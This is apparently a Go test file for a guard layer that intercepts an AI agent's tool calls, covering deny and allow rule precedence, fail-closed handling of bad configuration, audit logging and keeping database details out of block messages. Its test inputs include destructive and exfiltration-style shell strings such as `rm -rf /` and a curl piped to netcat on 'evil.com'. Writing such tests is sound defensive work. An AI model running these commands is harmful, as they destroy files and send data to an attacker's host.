package guard

import (
	"bytes"
	"context"
	"database/sql"
	"database/sql/driver"
	"encoding/json"
	"errors"
	"io"
	"log"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

func TestPreToolUseBlocksUnavailableInterceptConfig(t *testing.T) {
	conn, err := sql.Open("pgx", "postgres://invalid@127.0.0.1:1/unused?sslmode=disable")
	if err != nil {
		t.Fatal(err)
	}
	// A closed connection pool deterministically returns a database error before
	// connecting anywhere; this regression never uses the user's configured DB.
	if err := conn.Close(); err != nil {
		t.Fatal(err)
	}
	g := NewWithInterceptor(intercept.New(&db.DB{DB: conn}))
	blocked, message, _ := g.Hooks().PreToolUse(t.Context(), "Bash", json.RawMessage(`{"command":"local probe"}`))
	if !blocked || !strings.Contains(message, "平台管控") {
		t.Fatalf("configuration failure allowed tool execution: blocked=%v message=%q", blocked, message)
	}
	entries := g.Audit()
	if entries[len(entries)-1].Action != "block" {
		t.Fatal("configuration failure was not recorded as blocked")
	}
}

func TestConfigFailureDoesNotExposeDatabaseDetails(t *testing.T) {
	const diagnostic = "failed to connect host=internal-db.service.local user=svc_guard database=artex-internal"
	var logs bytes.Buffer
	previousOutput := log.Writer()
	log.SetOutput(&logs)
	t.Cleanup(func() { log.SetOutput(previousOutput) })
	for _, failKind := range []string{"tools", "rules", "judge"} {
		t.Run(failKind, func(t *testing.T) {
			logs.Reset()
			conn := sql.OpenDB(guardConfigFailureConnector{failKind: failKind, err: errors.New(diagnostic)})
			t.Cleanup(func() { _ = conn.Close() })
			g := NewWithInterceptor(intercept.New(&db.DB{DB: conn}))
			blocked, message, _ := g.Hooks().PreToolUse(t.Context(), "Bash", json.RawMessage(`{}`))
			if !blocked || !strings.Contains(message, "平台管控") {
				t.Fatalf("configuration failure did not block: blocked=%v message=%q", blocked, message)
			}
			for _, private := range []string{"internal-db.service.local", "svc_guard", "artex-internal"} {
				if strings.Contains(message, private) {
					t.Fatalf("model-facing block message exposed private database detail %q: %s", private, message)
				}
			}
			if !strings.Contains(logs.String(), diagnostic) {
				t.Fatal("complete configuration error was not saved in the server log")
			}
		})
	}
}

type guardConfigFailureConnector struct {
	failKind string
	err      error
}

func (c guardConfigFailureConnector) Connect(context.Context) (driver.Conn, error) {
	return guardConfigFailureConn{c}, nil
}
func (guardConfigFailureConnector) Driver() driver.Driver { return guardConfigFailureDriver{} }

type guardConfigFailureDriver struct{}

func (guardConfigFailureDriver) Open(string) (driver.Conn, error) {
	return nil, errors.New("use connector")
}

type guardConfigFailureConn struct{ config guardConfigFailureConnector }

func (guardConfigFailureConn) Prepare(string) (driver.Stmt, error) {
	return nil, errors.New("unexpected prepare")
}
func (guardConfigFailureConn) Close() error { return nil }
func (guardConfigFailureConn) Begin() (driver.Tx, error) {
	return nil, errors.New("unexpected transaction")
}
func (c guardConfigFailureConn) QueryContext(_ context.Context, query string, args []driver.NamedValue) (driver.Rows, error) {
	if strings.Contains(query, "FROM intercept_rules") {
		if c.config.failKind == "rules" {
			return nil, c.config.err
		}
		return &guardConfigFailureRows{columns: make([]string, 14)}, nil
	}
	if strings.Contains(query, "FROM settings") {
		key := args[0].Value.(string)
		if key == "intercept_enabled_tools" {
			if c.config.failKind == "tools" {
				return nil, c.config.err
			}
			return &guardConfigFailureRows{columns: []string{"value"}, value: `["Bash"]`}, nil
		}
		if key == "llm_judge_enabled" {
			return nil, c.config.err
		}
	}
	return nil, errors.New("unexpected query")
}

type guardConfigFailureRows struct {
	columns []string
	value   string
}

func (r *guardConfigFailureRows) Columns() []string { return r.columns }
func (r *guardConfigFailureRows) Close() error      { return nil }
func (r *guardConfigFailureRows) Next(dest []driver.Value) error {
	if r.value == "" {
		return io.EOF
	}
	dest[0] = r.value
	r.value = ""
	return nil
}

func TestExecuteExtraToolDenyAndStricterDecision(t *testing.T) {
	t.Parallel()

	t.Run("inner_deny_applies_when_wrapper_not_explicitly_enabled", func(t *testing.T) {
		ic := intercept.New(nil)
		ic.SetTestConfig([]db.InterceptRule{{
			ID: 1, Name: "deny inner", Enabled: true, Priority: 50,
			MatchTarget: "tool_name", MatchType: "regex", Action: "deny",
			Pattern: `^(?:probe_deferred|mcp__scan__run)$`, Message: "inner forbidden",
		}}, []string{"probe_deferred", "mcp__scan__run"})
		g := NewWithInterceptor(ic)
		for _, name := range []string{"probe_deferred", "mcp__scan__run"} {
			in := json.RawMessage(`{"tool_name":"` + name + `","params":{"target":"203.0.113.7"}}`)
			blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), "ExecuteExtraTool", in)
			if !blocked || !strings.Contains(msg, "inner forbidden") {
				t.Errorf("%s: blocked=%v msg=%q, want inner deny", name, blocked, msg)
			}
		}
	})

	t.Run("stricter_decision_wins", func(t *testing.T) {
		wrapperAllow := db.InterceptRule{
			ID: 1, Name: "allow wrapper", Enabled: true, Priority: 500,
			MatchTarget: "tool_name", MatchType: "regex", Action: "allow", Pattern: `^ExecuteExtraTool$`,
		}
		wrapperDeny := db.InterceptRule{
			ID: 2, Name: "deny wrapper", Enabled: true, Priority: 500,
			MatchTarget: "tool_name", MatchType: "regex", Action: "deny", Pattern: `^ExecuteExtraTool$`, Message: "wrapper forbidden",
		}
		inner := func(id int64, action, message string) db.InterceptRule {
			return db.InterceptRule{
				ID: id, Name: action + " inner", Enabled: true, Priority: 10,
				MatchTarget: "tool_name", MatchType: "regex", Action: action, Pattern: `^probe_deferred$`, Message: message,
			}
		}
		call := json.RawMessage(`{"tool_name":"probe_deferred","params":{}}`)
		tests := []struct {
			name      string
			rules     []db.InterceptRule
			wantBlock bool
			wantMsg   string
		}{
			{"inner deny beats wrapper allow", []db.InterceptRule{wrapperAllow, inner(3, "deny", "inner forbidden")}, true, "inner forbidden"},
			{"inner allow cannot relax wrapper deny", []db.InterceptRule{wrapperDeny, inner(4, "allow", "")}, true, "wrapper forbidden"},
			{"wrapper deny outranks inner ask", []db.InterceptRule{wrapperDeny, inner(5, "ask", "approve inner")}, true, "wrapper forbidden"},
			{"inner allow alone passes", []db.InterceptRule{inner(6, "allow", "")}, false, ""},
		}
		for _, tt := range tests {
			ic := intercept.New(nil)
			ic.SetTestConfig(tt.rules, []string{"ExecuteExtraTool", "probe_deferred"})
			blocked, msg, _ := NewWithInterceptor(ic).Hooks().PreToolUse(context.Background(), "ExecuteExtraTool", call)
			if blocked != tt.wantBlock || (tt.wantMsg != "" && !strings.Contains(msg, tt.wantMsg)) {
				t.Errorf("%s: blocked=%v msg=%q, want blocked=%v msg=%q", tt.name, blocked, msg, tt.wantBlock, tt.wantMsg)
			}
		}
	})
}

func TestUnknownInterceptActionFailsClosed(t *testing.T) {
	t.Parallel()
	for _, unknown := range []string{"", "approve", "bogus"} {
		ic := intercept.New(nil)
		ic.SetTestConfig([]db.InterceptRule{
			{
				ID: 99, Name: "corrupt-action", Enabled: true, Priority: 100,
				MatchTarget: "tool_name", MatchType: "exact", Pattern: "Bash",
				Action: unknown,
			},
		}, []string{"Bash"})
		blocked, msg, _ := NewWithInterceptor(ic).Hooks().PreToolUse(context.Background(), "Bash", []byte(`{"command":"echo hi"}`))
		if !blocked {
			t.Errorf("unknown intercept action %q must fail closed, but was allowed", unknown)
		}
		if !strings.Contains(msg, "未知拦截动作") {
			t.Errorf("unknown intercept action %q block message = %q, expected explicit unknown-action denial", unknown, msg)
		}
	}
}

func TestPreToolUseRecordsSingleFinalAuditEntryWithCommand(t *testing.T) {
	t.Parallel()
	const cmd = "rm -rf /tmp/example"

	ic := intercept.New(nil)
	ic.SetTestConfig([]db.InterceptRule{
		{
			ID: 1, Name: "deny rm", Enabled: true, Priority: 100,
			MatchTarget: "tool_name", MatchType: "exact", Pattern: "Bash",
			Action: "deny", Message: "denied by policy",
		},
	}, []string{"Bash"})
	g := NewWithInterceptor(ic)
	blocked, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", json.RawMessage(`{"command":"`+cmd+`"}`))
	if !blocked {
		t.Fatal("expected deny rule to block tool call")
	}
	audit := g.Audit()
	if len(audit) != 1 {
		t.Fatalf("audit entries = %d, want 1 single final verdict: %+v", len(audit), audit)
	}
	if audit[0].Action != "block" || audit[0].Command != cmd {
		t.Fatalf("audit[0] = %+v, want action=block and command=%q", audit[0], cmd)
	}

	gAllow := New()
	if blocked, _, _ := gAllow.Hooks().PreToolUse(context.Background(), "Bash", json.RawMessage(`{"command":"echo ok"}`)); blocked {
		t.Fatal("unexpected block without interceptor")
	}
	allowAudit := gAllow.Audit()
	if len(allowAudit) != 1 || allowAudit[0].Action != "allow" || allowAudit[0].Command != "echo ok" {
		t.Fatalf("allow audit = %+v, want single allow entry preserving command", allowAudit)
	}
}
